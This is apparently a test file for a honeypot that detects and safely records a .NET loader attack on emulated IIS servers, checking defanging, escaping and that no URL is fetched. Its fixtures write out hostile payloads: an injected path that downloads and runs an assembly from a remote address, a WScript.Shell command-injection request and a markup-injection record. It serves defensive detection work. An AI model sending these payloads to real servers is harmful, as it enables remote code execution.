"""A NemesIIS loader (stager): injected code that reads a header and loads a .NET program from it, with no command to run.

Seen on the decoy on 2026-12-12: 57 requests from one host in 27 seconds, a console that showed "Intruder
connected" over an empty terminal. These tests cover what is recorded, what the console and the evidence view show,
and that nothing in the request is ever fetched or run. The loader calls are built from fragments."""
import asyncio
import json
import os
import socket
import tempfile
import time
import unittest

from uninvited import nemesiis, screen
from uninvited.core import Knock
from uninvited.listeners import IisListener
from uninvited.store import Store
from tests.test_nemesiis import parsed, raw_of

SEP = "%E2%80%A8"
LOAD = "sysTem.refLection.Assem" + "bly.loaD(q)"
FETCH = "new%20SYSTem.neT.WeBCl" + "ient().DOWnlOAD" + "dAtA(N)"
HEADER = "X-YLIIXV"
URL = "ht" + "tp://93.184.216.34/data.bin"


def loader_path(header=HEADER, fetch=FETCH, load=LOAD, entry="Dxyz"):
    return ("/(X(A))/:%E2%80%9D,1)" + SEP + "%23iF%20V=0" + SEP + "eNd%20suB" + SEP + "ShareD%20sub%20nEW" + SEP +
            "DiM%20N=hTTPCONtexT.CUrrENT.ReQuest.hEaders(%E2%80%9c" + header + "%E2%80%9c)" + SEP +
            "dIM%20q=" + fetch + SEP + load + ".CrEaTEINsTANCE(%E2%80%9c" + entry + "%E2%80%9d)")


def req(value=URL, header=HEADER, **kw):
    return parsed(loader_path(header=header, **kw), headers={header.lower(): value} if value is not None else {})


class NoNetwork:
    """Any attempt to open a connection or resolve a name fails the test."""

    def __enter__(self):
        self.saved = (socket.socket.connect, socket.getaddrinfo, socket.gethostbyname)

        def guard(fn, pos):
            def inner(*a, **k):
                host = a[pos] if len(a) > pos else None
                if isinstance(host, tuple):
                    host = host[0]
                if not isinstance(host, str) or host in ("127.0.0.1", "::1", "localhost"):
                    return fn(*a, **k)
                raise AssertionError("the loader's address was contacted")
            return inner

        socket.socket.connect = guard(self.saved[0], 1)
        socket.getaddrinfo = guard(self.saved[1], 0)
        socket.gethostbyname = guard(self.saved[2], 0)
        return self

    def __exit__(self, *exc):
        socket.socket.connect, socket.getaddrinfo, socket.gethostbyname = self.saved


class DetectTests(unittest.TestCase):
    def test_a_download_loader_is_recognised_with_its_header_and_address(self):
        with NoNetwork():
            fact, dropper = nemesiis.stager(req())
        self.assertEqual((fact["kind"], fact["via"], fact["header"], fact["source"]),
                         ("assembly-load", "WebClient.DownloadData", HEADER, "url"))
        self.assertEqual(fact["urls"], ["hxxp://93[.]184[.]216[.]34/data[.]bin"])
        self.assertEqual(fact["entry"], "Dxyz")
        self.assertEqual((dropper.host, dropper.file), ("93.184.216.34", "data.bin"))
        json.dumps(fact)

    def test_bytes_carried_in_the_header_are_kept_as_a_size_and_a_short_hash_only(self):
        blob = "TVqQAAMAAAAEAAAA" * 40
        fact, dropper = nemesiis.stager(req(blob, fetch="Convert.FromBase" + "64String(N)"))
        self.assertEqual((fact["source"], fact["via"], fact["len"]), ("blob", "inline", len(blob)))
        self.assertRegex(fact["sha"], r"^[0-9a-f]{12}$")
        self.assertIsNone(dropper)
        self.assertNotIn(blob[:20], json.dumps(fact))

    def test_an_empty_or_missing_header_is_a_loader_with_no_source(self):
        for r in (req(""), req(None)):
            fact, dropper = nemesiis.stager(r)
            self.assertEqual((fact["source"], fact["urls"], fact["len"]), ("none", [], 0))
            self.assertIsNone(dropper)

    def test_a_private_address_is_text_and_never_a_dropper(self):
        fact, dropper = nemesiis.stager(req("ht" + "tp://10.1.2.3/a.bin"))
        self.assertEqual(fact["source"], "url")
        self.assertIsNone(dropper)
        self.assertEqual(fact["urls"], ["hxxp://10[.]1[.]2[.]3/a[.]bin"])

    def test_other_requests_are_not_loaders(self):
        for path in ("/", "/(X(1))/x", "/a/.../b", nemesiis.EXPLOIT_NAME,
                     "/q=Assem" + "bly.Load", loader_path(load="foo.loaD(q)")):
            self.assertIsNone(nemesiis.stager(parsed(path, headers={"x": "y"})), path)

    def test_letter_case_spaces_and_line_separators_do_not_hide_it(self):
        spaced = loader_path(load="sysTem.refLection.Assem" + "bly%20.%20loaD%20(q)")
        self.assertIsNotNone(nemesiis.stager(parsed(spaced, headers={HEADER.lower(): URL})))

    def test_a_download_string_loader_is_named_for_what_it_calls(self):
        fact, _ = nemesiis.stager(req(fetch="new%20WeBCl" + "ient().DownloadStr" + "ing(N)"))
        self.assertEqual(fact["via"], "WebClient.DownloadString")


class HostileInputTests(unittest.TestCase):
    def test_a_huge_header_value_is_never_stored(self):
        value = "A" * 200000
        fact, _ = nemesiis.stager(req(value))
        self.assertEqual(fact["len"], len(value))
        self.assertLess(len(json.dumps(fact)), 600)
        self.assertNotIn("A" * 40, json.dumps(fact))

    def test_a_long_address_is_cut_and_defanged(self):
        fact, _ = nemesiis.stager(req("ht" + "tp://93.184.216.34/" + "p" * 5000))
        self.assertEqual(fact["source"], "url")
        self.assertLessEqual(len(fact["urls"][0]), nemesiis.MAX_URL_SHOWN)
        self.assertNotIn("http", fact["urls"][0])

    def test_control_characters_and_non_ascii_never_reach_the_record(self):
        fact, _ = nemesiis.stager(req("ht" + "tp://93.184.216.34/a\x00\x1b[31m\u202e\r\n x"))
        shown = fact["urls"][0]
        self.assertTrue(all(32 <= ord(c) < 127 for c in shown), repr(shown))

    def test_a_flood_of_loader_words_is_answered_quickly(self):
        path = "/(X(A))/" + ("Assem" + "bly.loaD(q)%20") * 4000 + "headers(%22a%22)%20webclient"
        began = time.monotonic()
        nemesiis.stager(parsed(path, headers={"a": "b"}))
        nemesiis.commands(parsed(path, headers={"a": "b"}))
        self.assertLess(time.monotonic() - began, 1.0)

    def test_the_header_name_cannot_carry_anything_but_a_name(self):
        fact, _ = nemesiis.stager(req(header="X-A<b>"))
        self.assertRegex(fact["header"], r"^[A-Za-z0-9_-]*$")

    def test_the_text_of_a_garbage_fact_is_still_safe(self):
        for fact in ({}, {"urls": [5, None, "ht" + "tp://a.b/c"], "len": "x", "source": "url", "header": "<i>"},
                     {"source": "blob", "via": None, "len": -4, "header": "H" * 500}):
            text = nemesiis.stager_text(fact)
            self.assertLessEqual(len(text), 320)
            self.assertNotIn("http", text.lower())
            self.assertNotIn("<", text)


class CommandsTests(unittest.TestCase):
    def test_an_address_in_the_header_is_still_a_command_for_the_spotlight(self):
        self.assertEqual(nemesiis.commands(req()), [URL])

    def test_a_program_in_the_header_is_not(self):
        self.assertEqual(nemesiis.commands(req("TVqQ" * 100)), [])

    def test_a_shell_command_header_is_unchanged(self):
        path = ("/(X(A))/x" + SEP + "ShareD%20sub%20nEW" + SEP +
                "Dim%20o=CreateObject(%E2%80%9cWScript.Shell%E2%80%9d).Exec(HttpContext.Current.Request.Headers(%E2%80%9cX-Cmd%E2%80%9d))")
        self.assertEqual(nemesiis.commands(parsed(path, headers={"x-cmd": "whoami"})), ["whoami"])


class ListenerTests(unittest.TestCase):
    def send(self, value):
        sent: list[Knock] = []

        async def run():
            async def emit(k):
                sent.append(k)
            lst = IisListener({"port": 0}, emit, asyncio.Semaphore(4))
            server = await asyncio.start_server(lst._wrap, "127.0.0.1", 0)
            port = server.sockets[0].getsockname()[1]
            try:
                r, w = await asyncio.open_connection("127.0.0.1", port)
                w.write(raw_of(loader_path(), "GET", f"{HEADER}: {value}\r\n"))
                await w.drain()
                data = await asyncio.wait_for(r.read(4096), 5)
                w.close()
            finally:
                server.close()
            return data

        return asyncio.run(run()), sent

    def test_the_request_is_logged_as_a_loader_and_the_address_goes_to_the_dropper_table(self):
        data, sent = self.send(URL)
        self.assertTrue(data.startswith(b"HTTP/1.1 200"), data[:40])
        self.assertEqual(len(sent), 1)
        k = sent[0]
        self.assertEqual(k.detail["exploit"], nemesiis.EXPLOIT_NAME)
        fact = k.detail["nemesiis"]["stager"]
        self.assertEqual((fact["header"], fact["source"]), (HEADER, "url"))
        self.assertEqual([d.url for d in k.droppers], ["ht" + "tp://93.184.216.34/data.bin"])
        self.assertEqual(k.detail["emulated"], "nemesiis-vulnerable")
        json.dumps(k.detail)

    def test_nothing_is_fetched_whatever_the_header_says(self):
        with NoNetwork():
            data, sent = self.send("ht" + "tp://localhost:9/never")
        self.assertTrue(data.startswith(b"HTTP/1.1 200"))
        self.assertEqual(sent[0].detail["nemesiis"]["stager"]["source"], "url")


class ConsoleTests(unittest.TestCase):
    def setUp(self):
        self.store = Store(os.path.join(tempfile.mkdtemp(), "t.db"))
        self.now = int(time.time())

    def tearDown(self):
        self.store.close()

    def visit(self, ip, ts, stager=None, steps=()):
        k = Knock("IIS", ip, 8086, ts=ts)
        k.iso, k.country, k.kind, k.isp = "SG", "Singapore", "attack", "Example Hosting"
        k.detail = {"exploit": nemesiis.EXPLOIT_NAME, "emulated": "nemesiis-vulnerable", "shell": list(steps),
                    "nemesiis": {"features": ["cookieless"], "stager": stager} if stager else {"features": ["cookieless"]}}
        self.store.record(k)

    def fact(self, **kw):
        base = {"kind": "assembly-load", "via": "WebClient.DownloadData", "header": HEADER, "source": "url",
                "urls": ["hxxp://93[.]184[.]216[.]34/data[.]bin"], "len": 0, "sha": "", "entry": "Dxyz"}
        return {**base, **kw}

    def test_a_loader_only_session_is_not_an_empty_console(self):
        for i in range(57):
            self.visit("198.51.100.7", self.now - 60 + i, self.fact())
        out = screen.build(self.store, True, self.now)
        s = out["session"]
        self.assertEqual(out["state"], "live")
        self.assertEqual(out["commands"], 0)
        self.assertEqual(len(s["lines"]), 1)
        note = s["lines"][0]
        self.assertTrue(note["stager"])
        self.assertEqual(note["cmd"], "")
        self.assertIn("hxxp://93[.]184[.]216[.]34/data[.]bin", note["out"])
        self.assertEqual((s["stager"]["requests"], s["requests"]), (57, 57))
        self.assertEqual(s["stager"]["header"], HEADER)
        self.assertEqual(s["stager"]["text"], note["out"])
        json.dumps(out)

    def test_the_note_does_not_change_while_the_attempts_go_on(self):
        self.visit("198.51.100.8", self.now - 30, self.fact())
        first = screen.build(self.store, True, self.now)["session"]["lines"][0]
        for i in range(5):
            self.visit("198.51.100.8", self.now - 20 + i, self.fact())
        again = screen.build(self.store, True, self.now)["session"]["lines"][0]
        self.assertEqual((first["ts"], first["cmd"], len(first["out"])), (again["ts"], again["cmd"], len(again["out"])))

    def test_commands_typed_in_the_same_session_come_after_the_note(self):
        self.visit("198.51.100.9", self.now - 50, self.fact())
        self.visit("198.51.100.9", self.now - 20, steps=[{"cmd": "whoami", "out": "x", "honey": False}])
        lines = screen.build(self.store, True, self.now)["session"]["lines"]
        self.assertEqual([bool(x.get("stager")) for x in lines], [True, False])
        self.assertEqual(lines[1]["cmd"], "whoami")

    def test_an_ordinary_exploit_session_has_no_loader_field(self):
        self.visit("198.51.100.10", self.now - 10, steps=[{"cmd": "whoami", "out": "x", "honey": False}])
        s = screen.build(self.store, True, self.now)["session"]
        self.assertNotIn("stager", s)
        self.assertEqual(len(s["lines"]), 1)

    def test_a_forged_record_cannot_put_markup_or_a_link_on_the_page(self):
        bad = self.fact(header="X<b>onerror=1</b>", urls=["ht" + "tp://evil.example/x\"><script>"], entry="<i>",
                        sha="zz;<", via="<x>", len="NaN")
        self.visit("198.51.100.11", self.now - 5, bad)
        s = screen.build(self.store, True, self.now)["session"]
        shown = json.dumps(s["stager"]) + s["lines"][0]["out"]
        self.assertNotIn("<", shown)
        self.assertNotIn("http", shown.lower())

    def test_a_record_that_is_not_a_loader_is_ignored(self):
        self.visit("198.51.100.12", self.now - 5, {"kind": "something-else"})
        self.assertNotIn("stager", screen.build(self.store, True, self.now)["session"])

    def test_the_evidence_view_says_what_the_request_was(self):
        self.visit("198.51.100.13", self.now - 5, self.fact())
        events = self.store.evidence("198.51.100.13")["events"]
        self.assertIn("Loader: fetches a .NET assembly from hxxp://93[.]184[.]216[.]34/data[.]bin", events[0]["loader"])


class PageTests(unittest.TestCase):
    """The page reads the new fields as text. Checked in the source: it has to render the loader line, name the
    state honestly and not call a loader a command."""

    @classmethod
    def setUpClass(cls):
        path = os.path.join(os.path.dirname(__file__), "..", "static", "index.html")
        with open(path, encoding="utf-8") as fh:
            cls.page = fh.read()

    def test_the_console_has_a_loader_line_and_an_honest_state(self):
        self.assertIn("if(ln.stager)", self.page)
        self.assertIn("Loader attempts in progress", self.page)
        self.assertIn("Connected, no commands yet", self.page)
        self.assertIn("exploit request", self.page)

    def test_the_loader_line_is_escaped_text(self):
        line = next(l for l in self.page.splitlines() if "if(ln.stager)" in l)
        self.assertIn("esc(ln.out)", line)

    def test_the_evidence_view_shows_the_loader_sentence_escaped(self):
        self.assertIn("esc(e.loader)", self.page)


if __name__ == "__main__":
    unittest.main()
